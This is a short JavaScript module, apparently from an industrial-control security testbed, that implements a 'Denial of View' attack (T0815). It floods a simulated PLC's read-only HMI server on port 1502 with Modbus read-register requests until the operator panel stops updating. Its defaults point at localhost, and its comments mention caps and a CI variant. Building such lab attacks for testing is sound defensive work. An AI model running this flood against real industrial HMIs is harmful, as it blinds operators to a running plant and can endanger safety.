// a5.js - A5: Denial of View (T0815) against the PLC's read-only HMI server
// (:1502). A read flood (FC4 status registers) saturates the HMI worker, so the
// station's HMI client can no longer poll it: the 3D panel stops updating while
// the factory keeps running untouched (the scan and :502 I/O are on other
// threads). Bounded by the caps; CI runs a short, low-connection variant.
import { runFlood } from './flood.js';
import { buildAdu, reqReadRegisters, FC } from '../server/modbus.js';

export const META = Object.freeze({
  id: 'A5',
  technique: 'T0815',
  name: 'Denial of View',
  target: 'hmi',
  impact: 'HMI read flood -> panel stops updating; plant keeps running',
});

// The ADU blasted at the HMI server: read the 6 status registers (FC4).
const ADU = buildAdu(1, 1, reqReadRegisters(FC.READ_INPUT_REGISTERS, 0, 6));

/**
 * Live A5 flood of the read-only HMI server. `port` here is the HMI port (1502).
 */
export function runLive({ port, host = '127.0.0.1', durationMs = 6_000, connections = 40, burst = 4, labels = null, onProgress = null } = {}) {
  return runFlood({ port, host, durationMs, connections, burst, aduBytes: ADU, meta: META, labels, onProgress });
}
